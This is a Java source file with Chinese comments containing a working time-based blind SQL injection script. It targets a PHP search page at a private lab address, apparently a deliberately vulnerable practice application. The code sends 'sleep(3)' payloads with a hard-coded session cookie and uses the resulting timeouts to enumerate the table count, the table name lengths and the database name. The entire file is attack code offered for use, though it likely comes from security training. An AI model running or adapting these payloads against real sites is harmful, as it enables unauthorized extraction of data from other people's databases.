package anquang;

import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.text.MessageFormat;

/**
 * 测试mysql时间盲注
 */
public class RobustTimeBlindCheckJava8 {
    private static String cookie = "security_level=0; PHPSESSID=osputge024flpb2ohndqlcugi4";
    private static String url = "http://10.0.0.129:9999/sqli_15.php?action=search&title={0}";

    public static void main(String[] args) throws Exception {
        getDataTableNameLength(getDataTableName());
    }

    // 1、通过数据库存在几个表，判断每个表的长度
    public static void getDataTableNameLength(int length) throws Exception {
        for (int i = 0; i < length; i++) {
            for (int j = 1; j <= 10; j++) {
                String parm =
                    "Iron Man' and (select length(table_name) from information_schema.tables where table_schema = database() limit "
                        + i + ",1) = " + j + " and sleep(3) -- ";
                System.out.println("请求地址：" + MessageFormat.format(url, parm));
                boolean timeBased = isTimeBased(MessageFormat.format(url, URLEncoder.encode(parm, "UTF-8")));
                if (timeBased) {
                    System.out.println("表长度：" + j);
                    continue;
                }
            }
        }

    }

    // 获取数据库共有几个表
    public static int getDataTableName() throws Exception {
        for (int i = 1; i <= 100; i++) {
            String parm =
                "Iron Man' and (select count(table_name) from information_schema.tables where table_schema = database())="
                    + i + " and sleep(3) -- ";
            boolean timeBased = isTimeBased(MessageFormat.format(url, URLEncoder.encode(parm, "UTF-8")));
            if (timeBased) {
                return i;
            }
        }
        return 0;
    }

    // 1、传入对应数据库名称的长度
    // 2、通过substr截取数据库名称，在通过ascii转为数字判断是否相等，获取对应ASCII码
    // 3、转为对应字符，获取数据库名称
    public static void getDataName(int length) throws Exception {
        StringBuffer sb = new StringBuffer();
        for (int i = 1; i <= length; i++) {
            for (int j = 33; j <= 127; j++) {
                String parm = "Iron Man' and ascii(substr(database()," + i + ",1))=" + j + " and sleep(3) -- ";
                boolean timeBased = isTimeBased(MessageFormat.format(url, URLEncoder.encode(parm, "UTF-8")));
                if (timeBased) {
                    sb.append((char)j);
                }
            }
        }
        System.out.println("数据库名称：" + sb.toString());
    }

    // 获取当前数据库名称的长度
    public static int getLength() throws Exception {
        for (int i = 1; i <= 10; i++) {
            String parm = "Iron Man' and length(DATABASE())=" + i + " and sleep(3) -- ";
            boolean timeBased = isTimeBased(MessageFormat.format(url, URLEncoder.encode(parm, "UTF-8")));
            if (timeBased) {
                return i;
            }
        }
        return 0;
    }

    public static boolean isTimeBased(String urlStr) {
        try {
            long start = System.currentTimeMillis();
            URL url = new URL(urlStr);
            HttpURLConnection conn = (HttpURLConnection)url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(1000);
            conn.setReadTimeout(1000);
            // 设置请求头（可选）
            conn.setRequestProperty("Cookie", cookie);
            int responseCode = conn.getResponseCode();
        } catch (Exception e) {
            if (e instanceof java.net.SocketTimeoutException) {
                System.out.println("请求超时！");
                return true;
            } else {
                System.out.println("请求失败：" + e.getMessage());
                return false;
            }
        }
        return false;
    }

}
